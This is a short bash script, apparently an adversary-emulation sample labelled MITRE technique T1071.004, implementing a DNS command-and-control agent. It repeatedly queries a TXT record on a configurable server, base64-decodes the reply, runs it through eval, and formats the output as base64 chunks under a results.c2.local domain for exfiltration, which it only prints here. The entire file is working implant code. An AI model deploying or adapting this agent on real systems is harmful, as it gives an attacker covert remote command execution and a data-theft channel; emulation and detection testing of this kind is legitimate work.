#!/bin/bash
# T1071.004 – DNS C2 Agent
# Queries DNS TXT records for base64-encoded commands, executes them
C2_SERVER="${1:-127.0.0.1}"
C2_PORT="${2:-5354}"
BEACON_DOMAIN="beacon.c2.local"
SLEEP="${3:-10}"
echo "[*] DNS C2 Agent — querying ${BEACON_DOMAIN} via ${C2_SERVER}:${C2_PORT} every ${SLEEP}s"
while true; do
    # Query TXT record for command
    raw=$(dig +short TXT "$BEACON_DOMAIN" @"$C2_SERVER" -p "$C2_PORT" 2>/dev/null | tr -d '"')
    if [ -n "$raw" ]; then
        cmd=$(echo "$raw" | base64 -d 2>/dev/null)
        echo "[+] Received command: $cmd"
        output=$(eval "$cmd" 2>&1 || true)
        echo "[*] Output: $output"
        # In real C2: POST result back via DNS or HTTP
        echo "$output" | base64 | while read chunk; do
            echo "[DNS-exfil] ${chunk}.results.c2.local"
        done
    fi
    sleep "$SLEEP"
done
